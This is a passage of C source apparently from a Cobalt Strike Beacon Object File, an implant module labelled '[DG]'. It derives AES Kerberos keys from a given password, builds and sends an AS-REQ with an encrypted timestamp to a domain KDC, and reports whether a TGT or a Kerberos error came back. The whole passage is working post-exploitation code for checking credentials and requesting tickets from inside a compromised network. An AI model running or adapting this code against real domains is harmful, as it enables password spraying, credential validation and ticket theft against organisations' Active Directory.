        if (!ber_peek_tlv(p, end - p, 0, &tag, &hdr, &vlen)) return -1;
        p += hdr;
        end = p + vlen;
    }

    //find [6] error-code
    while (p < end) {
        if ((end - p) < 2) break;
        uint8_t tag = *p;
        uint32_t off = 1;
        uint32_t fldLen = 0;
        if (!ber_read_len(p, end - p, &off, &fldLen)) break;

        if (tag == 0xA6) {  // error-code [6]
            const uint8_t* inner = p + off;
            uint32_t innerLen = fldLen;
            if (inner < end && inner[0] == 0x02) {  //iNTEGER
                uint32_t ioff = 1;
                uint32_t ilen = 0;
                if (ber_read_len(inner, innerLen, &ioff, &ilen) && ilen > 0 && ilen <= 4) {
                    int code = 0;
                    for (uint32_t i = 0; i < ilen; ++i) {
                        code = (code << 8) | inner[ioff + i];
                    }
                    return code;
                }
            }
        }

        p += off + fldLen;
    }

    return -1;
}


//helper: build pa-pac-request

static BOOL build_pa_pac_request(BOOL includePac, DG_BUFFER* out)
{
    KERB_PA_PAC_REQUEST req = {0};
    req.include_pac = includePac ? 1 : 0;
    return DgKrbEncodePaPacRequest(&req, out);
}


//helper: build pa-enc-timestamp

static BOOL build_pa_enc_timestamp(
    int etype,
    const DG_BUFFER* ltk,
    DG_BUFFER* out)
{
    DgBufClear(out);

    //build timestamp structure
    KERB_ENCRYPTED_TIMESTAMP ts = {0};
    get_current_kerb_time(&ts.timestamp);
    ts.bit_mask = 0;  //no optional usec
    ts.usec = 0;

    //encode timestamp to DER
    DG_BUFFER tsDer = {0};
    if (!DgKrbEncodeEncryptedTimestamp(&ts, &tsDer)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] PA-ENC-TS: encode timestamp failed");
        return FALSE;
    }

    //encrypt with key usage 1 (PA-ENC-TIMESTAMP)
    DG_BUFFER cipher = {0};
    if (!DgKrbEncrypt(etype, KU_AsReqPaEncTimestamp, ltk, &tsDer, &cipher)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] PA-ENC-TS: encrypt failed");
        DgBufFree(&tsDer);
        return FALSE;
    }
    DgBufFree(&tsDer);

    //build EncryptedData structure
    KERB_ENCRYPTED_DATA ed = {0};
    ed.encryption_type = etype;
    ed.bit_mask = 0;  //no kvno
    ed.cipher_text.length = cipher.length;
    ed.cipher_text.value = cipher.data;

    BOOL ok = DgKrbEncodeEncryptedData(&ed, out);
    DgBufFree(&cipher);

    return ok;
}


//helper: build as-req

static BOOL build_as_request(
    const char* realm,
    const char* cname,
    int etype,
    const DG_BUFFER* paPacReq,
    const DG_BUFFER* paEncTs,
    DG_BUFFER* out)
{
    DgBufClear(out);

    //build preauth data linked list
    KERB_KDC_REQUEST_preauth_data_Element* paHead = NULL;
    KERB_KDC_REQUEST_preauth_data_Element* paTail = NULL;

    //add PA-ENC-TIMESTAMP first (type 2)
    if (paEncTs && paEncTs->length > 0) {
        KERB_KDC_REQUEST_preauth_data_Element* node =
            (KERB_KDC_REQUEST_preauth_data_Element*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
                sizeof(KERB_KDC_REQUEST_preauth_data_Element));
        if (node) {
            node->next = NULL;
            node->value.preauth_data_type = 2;  //pA-ENC-TIMESTAMP
            node->value.preauth_data.length = paEncTs->length;
            node->value.preauth_data.value = (uint8_t*)LocalAlloc(LMEM_FIXED, paEncTs->length);
            if (node->value.preauth_data.value)
                MSVCRT$memcpy(node->value.preauth_data.value, paEncTs->data, paEncTs->length);
            if (!paHead) paHead = node;
            else paTail->next = node;
            paTail = node;
        }
    }

    //add PA-PAC-REQUEST (type 128)
    if (paPacReq && paPacReq->length > 0) {
        KERB_KDC_REQUEST_preauth_data_Element* node =
            (KERB_KDC_REQUEST_preauth_data_Element*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
                sizeof(KERB_KDC_REQUEST_preauth_data_Element));
        if (node) {
            node->next = NULL;
            node->value.preauth_data_type = 128;  //pA-PAC-REQUEST
            node->value.preauth_data.length = paPacReq->length;
            node->value.preauth_data.value = (uint8_t*)LocalAlloc(LMEM_FIXED, paPacReq->length);
            if (node->value.preauth_data.value)
                MSVCRT$memcpy(node->value.preauth_data.value, paPacReq->data, paPacReq->length);
            if (!paHead) paHead = node;
            else paTail->next = node;
            paTail = node;
        }
    }

    //build request body
    KERB_KDC_REQUEST_BODY body = {0};

    //kDCOptions: forwardable | proxiable | renewable | canonicalize = 0x40800010
    uint8_t kdcOpts[4] = {0x40, 0x80, 0x00, 0x10};
    body.kdc_options.length = 32;
    body.kdc_options.value = (uint8_t*)LocalAlloc(LMEM_FIXED, 4);
    if (body.kdc_options.value) MSVCRT$memcpy(body.kdc_options.value, kdcOpts, 4);

    //client name (if provided)
    if (cname && *cname) {
        body.bit_mask |= KERB_KDC_REQUEST_BODY_client_name_present;
        body.client_name.name_type = 1;  //nT-PRINCIPAL

        KERB_PRINCIPAL_NAME_name_string_Element* cn =
            (KERB_PRINCIPAL_NAME_name_string_Element*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
                sizeof(KERB_PRINCIPAL_NAME_name_string_Element));
        if (cn) {
            cn->next = NULL;
            uint32_t cnLen = MSVCRT$strlen(cname);
            cn->value = (char*)LocalAlloc(LMEM_FIXED, cnLen + 1);
            if (cn->value) {
                MSVCRT$memcpy(cn->value, cname, cnLen);
                cn->value[cnLen] = '\0';
            }
            body.client_name.name_string = cn;
        }
    }

    //realm (lowercase)
    {
        uint32_t realmLen = MSVCRT$strlen(realm);
        body.realm = (char*)LocalAlloc(LMEM_FIXED, realmLen + 1);
        if (body.realm) {
            for (uint32_t i = 0; i < realmLen; i++) {
                char c = realm[i];
                body.realm[i] = (c >= 'A' && c <= 'Z') ? (c + 32) : c;
            }
            body.realm[realmLen] = '\0';
        }
    }

    //server name: krbtgt/realm
    body.bit_mask |= KERB_KDC_REQUEST_BODY_server_name_present;
    body.server_name.name_type = 2;  //nT-SRV-INST
    {
        KERB_PRINCIPAL_NAME_name_string_Element* sn1 =
            (KERB_PRINCIPAL_NAME_name_string_Element*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
                sizeof(KERB_PRINCIPAL_NAME_name_string_Element));
        KERB_PRINCIPAL_NAME_name_string_Element* sn2 =
            (KERB_PRINCIPAL_NAME_name_string_Element*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
                sizeof(KERB_PRINCIPAL_NAME_name_string_Element));
        if (sn1 && sn2) {
            sn1->value = (char*)LocalAlloc(LMEM_FIXED, 7);
            if (sn1->value) MSVCRT$memcpy(sn1->value, "krbtgt", 7);
            sn1->next = sn2;

            uint32_t realmLen = MSVCRT$strlen(body.realm);
            sn2->value = (char*)LocalAlloc(LMEM_FIXED, realmLen + 1);
            if (sn2->value) MSVCRT$memcpy(sn2->value, body.realm, realmLen + 1);
            sn2->next = NULL;

            body.server_name.name_string = sn1;
        }
    }

    //time fields
    get_current_kerb_time(&body.endtime);
    add_hours_to_time(&body.endtime, 10);  // +10 hours

    body.bit_mask |= KERB_KDC_REQUEST_BODY_renew_until_present;
    get_current_kerb_time(&body.renew_until);
    add_hours_to_time(&body.renew_until, 24 * 7);  // +7 days

    //nonce
    body.nonce = (int32_t)(g_api.pGetTickCount() ^ 0x6B657262);
    if (body.nonce == 0) body.nonce = 0x13579BDF;

    //encryption types - just the one we're using
    KERB_KDC_REQUEST_BODY_encryption_type_Element* etNode =
        (KERB_KDC_REQUEST_BODY_encryption_type_Element*)LocalAlloc(LMEM_FIXED | LMEM_ZEROINIT,
            sizeof(KERB_KDC_REQUEST_BODY_encryption_type_Element));
    if (etNode) {
        etNode->value = etype;
        etNode->next = NULL;
        body.encryption_type = etNode;
    }

    //build request
    KERB_KDC_REQUEST req = {0};
    req.version = 5;
    req.message_type = 10;  //aS-REQ

    if (paHead) {
        req.bit_mask |= KERB_KDC_REQUEST_preauth_data_present;
        req.preauth_data = paHead;
    }
    req.request_body = body;

    //encode
    BOOL ok = DgKrbEncodeAsRequest(&req, out);

    //cleanup (note: structures point to allocated memory that encoder may have copied)
    //in a production implementation we'd track all allocations

    return ok;
}


//as-req probe 

BOOL DgKrbProbeAsReq(
    const wchar_t* realm,
    const wchar_t* username,
    const wchar_t* password,
    const wchar_t* kdcOverride,
    BOOL includePac,
    AS_REQ_RESULT* result)
{
    MSVCRT$memset(result, 0, sizeof(AS_REQ_RESULT));
    result->kind = ASREQ_NET_ERROR;

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] DgKrbProbeAsReq: entering");

    //1 Build salt
    wchar_t salt[512] = {0};
    DgKrbBuildSalt(realm, username, salt, 512);
    wcscpy_safe(result->saltUsed, 256, salt);

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] AS-REQ: salt built");

    //2 Derive long-term key (try AES256 first, then AES128)
    int etype = 18;  //aES256
    int iters = 4096;
    DG_BUFFER ltk = {0};

    if (!DgKrbHashPassword(etype, password, salt, iters, &ltk)) {
        etype = 17;  //aES128
        if (!DgKrbHashPassword(etype, password, salt, iters, &ltk)) {
            BeaconPrintf(CALLBACK_OUTPUT, "[DG] AS-REQ: key derivation failed");
            result->kind = ASREQ_ENCODE_ERROR;
            return FALSE;
        }
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] AS-REQ: LTK derived, etype=%d len=%d", etype, ltk.length);

    //3 Build PA-ENC-TIMESTAMP
    DG_BUFFER paEncTs = {0};
    if (!build_pa_enc_timestamp(etype, &ltk, &paEncTs)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] AS-REQ: PA-ENC-TIMESTAMP failed");
        DgBufFree(&ltk);
        result->kind = ASREQ_ENCODE_ERROR;
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] AS-REQ: PA-ENC-TIMESTAMP built, len=%d", paEncTs.length);

    //4 Build PA-PAC-REQUEST
    DG_BUFFER paPacReq = {0};
    if (includePac) {
        build_pa_pac_request(TRUE, &paPacReq);
    }

    //5 Convert realm/username to ASCII uppercase
    char realmA[256] = {0};
    char cnameA[128] = {0};
    wcs_to_ascii(realm, realmA, sizeof(realmA));
    wcs_to_ascii(username, cnameA, sizeof(cnameA));

    //uppercase realm
    for (int i = 0; realmA[i]; i++) {
        if (realmA[i] >= 'a' && realmA[i] <= 'z') realmA[i] -= 32;
    }

    //6 Build AS-REQ
    DG_BUFFER asreq = {0};
    if (!build_as_request(realmA, cnameA, etype, &paPacReq, &paEncTs, &asreq)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] AS-REQ: encode failed");
        DgBufFree(&ltk);
        DgBufFree(&paEncTs);
        DgBufFree(&paPacReq);
        result->kind = ASREQ_ENCODE_ERROR;
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] AS-REQ: encoded, len=%d", asreq.length);

    //free preauth buffers now (they've been copied into asreq)
    DgBufFree(&ltk);
    DgBufFree(&paEncTs);
    DgBufFree(&paPacReq);

    //7 Send to KDC
    BeaconPrintf(CALLBACK_OUTPUT, "[DG] AS-REQ: sending to KDC...");

    DG_BUFFER response = {0};
    if (!DgKdcSendRequest(&asreq, kdcOverride, &response)) {
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] AS-REQ: KDC send failed");
        DgBufFree(&asreq);
        result->kind = ASREQ_NET_ERROR;
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] AS-REQ: KDC responded, len=%d", response.length);

    //8 Check for error code 52 (RESPONSE_TOO_BIG) - retry with TCP
    if (response.length > 0) {
        int errCode = parse_kerb_error_code(response.data, response.length);
        if (errCode == 52) {
            BeaconPrintf(CALLBACK_OUTPUT, "[DG] AS-REQ: KRB_ERR_RESPONSE_TOO_BIG, retrying TCP");
            DgBufFree(&response);

            //reuse the same AS-REQ, just send via TCP
            if (!DgKdcSendRequestTcp(&asreq, kdcOverride, &response)) {
                DgBufFree(&asreq);
                result->kind = ASREQ_NET_ERROR;
                return FALSE;
            }
        }
    }

    DgBufFree(&asreq);

    //9 Parse response
    if (response.length > 0 && response.data[0] == 0x6B) {
        //aS-REP (tag 0x6B = APPLICATION 11)
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] AS-REQ: got AS-REP");
        result->kind = ASREQ_SUCCESS;
        DgBufCopy(&result->rawRepDer, &response);
        DgBufFree(&response);
        return TRUE;
    }

    //check if it's a Kerberos error
    if (response.length > 0 && response.data[0] == 0x7E) {
        //kRB-ERROR (tag 0x7E = APPLICATION 30)
        int errCode = parse_kerb_error_code(response.data, response.length);
        BeaconPrintf(CALLBACK_OUTPUT, "[DG] AS-REQ: got KRB-ERROR code=%d", errCode);
        result->kind = ASREQ_KERB_ERROR;
        result->kerbErrorCode = errCode;
        DgBufFree(&response);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[DG] AS-REQ: unknown response tag=0x%02X",
                 response.length > 0 ? response.data[0] : 0);
    DgBufFree(&response);
    result->kind = ASREQ_NET_ERROR;
    return FALSE;
}
